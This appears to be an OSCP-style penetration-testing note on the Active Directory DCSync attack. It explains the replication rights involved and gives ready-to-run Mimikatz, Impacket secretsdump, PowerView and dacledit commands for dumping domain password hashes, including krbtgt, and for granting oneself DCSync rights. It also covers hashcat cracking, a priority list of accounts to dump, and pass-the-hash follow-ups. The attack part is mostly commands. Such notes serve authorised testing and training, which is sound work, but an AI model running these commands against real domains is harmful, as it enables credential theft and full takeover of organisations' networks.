# DCSync

## When

You have an account with replication rights on the domain, or `WriteDACL` on the domain object. No code execution on the DC is needed.

## Goal

Impersonate a Domain Controller and ask it to replicate the password hashes of any account, including `krbtgt`.

## How it works

Domains use several DCs for redundancy. They synchronize through the **Directory Replication Service (DRS) Remote Protocol**: a DC asks for changes with the `IDL_DRSGetNCChanges` API.

DCSync abuses that API: you send the same request a DC would send, and the real DC answers with the hashes.

### Rights required

- **Replicating Directory Changes**
- **Replicating Directory Changes All**
- **Replicating Directory Changes in Filtered Set**

By default these are held by `Domain Admins`, `Enterprise Admins`, `Administrators` and the DC machine accounts.

> Any account with those rights can dump **any** user, including `krbtgt`. BloodHound shows this as the `DCSync` edge.

## Attacks

### 1. From the target (Mimikatz)

```powershell
.\mimikatz.exe
lsadump::dcsync /user:<domain>\<target-user>
lsadump::dcsync /user:<domain>\krbtgt
```

> The domain is the NetBIOS name, **without** the TLD: `corp`, not `corp.com`. Needs an account with replication rights, not necessarily Domain Admin.

```powershell
lsadump::dcsync /domain:<domain> /user:<domain>\<target-user> /csv
```

> `/csv` writes the output to a file, easier to copy than the console.

### 2. From Kali (Impacket)

```shell
impacket-secretsdump -just-dc-user <target-user> <domain>/<user>:'<pass>'@<dc-ip>
```

> `-just-dc-user` dumps one account. Use `krbtgt` to forge a [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]].

```shell
impacket-secretsdump -just-dc-user krbtgt <domain>/<user>:'<pass>'@<dc-ip>
impacket-secretsdump -just-dc-ntlm <domain>/<user>:'<pass>'@<dc-ip>
impacket-secretsdump <domain>/<user>:'<pass>'@<dc-ip>
```

> `-just-dc-ntlm` dumps NTLM hashes only, without the Kerberos keys: faster and enough for pass-the-hash. Without any flag you get everything, including the `krbtgt` keys and the domain SID.

```shell
impacket-secretsdump -hashes :<ntlm> <domain>/<user>@<dc-ip>
```

> Same attack with an NTLM hash instead of a password.

### 3. Grant yourself the rights (WriteDACL)

```powershell
Add-DomainObjectAcl -TargetIdentity "DC=<domain>,DC=<tld>" -PrincipalIdentity <user> -Rights DCSync
```

> Needs `WriteDACL` on the domain object. PowerView required. Then run the DCSync command above.

```shell
impacket-dacledit -action write -rights DCSync -principal <user> -target-dc <dc> <domain>/<user>:'<pass>'
```

> Impacket equivalent, from Kali.

### 4. Crack the hashes

```shell
hashcat -m 1000 ntlm.txt <wordlist> -r <rule>
```

> `-m 1000` is NTLM. Only needed if you want the cleartext: for pass-the-hash the hash itself is enough.

## What to dump, in order

```text
krbtgt                    → Golden Ticket, full domain persistence
Administrator             → direct access to the DC
Domain Admins members     → other privileged accounts
service accounts          → often reused elsewhere
```

> `krbtgt` is the highest value: with its hash you can forge a ticket for any user. Do not change the `krbtgt` password twice: it breaks replication and is a destructive change.

## Dangerous Settings

```text
DCSync rights on a non-admin account   # full domain dump
WriteDACL on the domain object         # grant yourself DCSync
krbtgt hash exposed                    # Golden Ticket
No monitoring on DRS traffic           # the attack is quiet
```

## Next

| Finding | Go to |
| --- | --- |
| `krbtgt` hash | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket\|Golden Ticket]] |
| Administrator hash | `impacket-wmiexec -hashes :<hash> <domain>/administrator@<dc-ip>` |
| Other hashes | pass-the-hash on every host |
| Need the rights | [[Notes Theory\|Notes Theory]] for ACLs |

## Related

- [[OSCP/TTP/🗄️ Active Directory/Credential Access/Kerberoasting|Kerberoasting]]
- [[AS-REP Roasting|AS-REP Roasting]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Golden Ticket|Golden Ticket]]
- [[OSCP/TTP/🗄️ Active Directory/Playbook|Assumed Breach]]
